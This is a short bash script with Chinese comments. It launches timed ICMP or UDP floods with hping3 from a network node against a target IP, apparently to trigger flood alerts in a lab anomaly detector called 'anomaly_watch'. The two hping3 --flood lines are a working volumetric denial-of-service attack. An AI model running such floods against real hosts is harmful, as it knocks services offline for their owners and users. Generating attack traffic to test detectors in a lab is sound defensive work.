#!/usr/bin/env bash
# flood.sh - ICMP 或 UDP flood（補 volumetric DoS）。觸發 anomaly_watch 的 icmp_flood / udp_flood。
# usage: ./flood.sh [attacker_node] [target_ip] [icmp|udp] [duration_s] [dst_port(udp)]
set -uo pipefail
NODE="${1:-Border}"; TARGET="${2:-192.168.20.100}"; PROTO="${3:-icmp}"; DUR="${4:-6}"; PORT="${5:-53}"
echo "${PROTO} flood ${NODE} -> ${TARGET} (${DUR}s)"
if [[ "$PROTO" == "udp" ]]; then
  mx "$NODE" timeout "${DUR}s" hping3 --udp -p "$PORT" --flood "$TARGET" 2>&1 | tail -3 || true
else
  mx "$NODE" timeout "${DUR}s" hping3 --icmp --flood "$TARGET" 2>&1 | tail -3 || true
fi
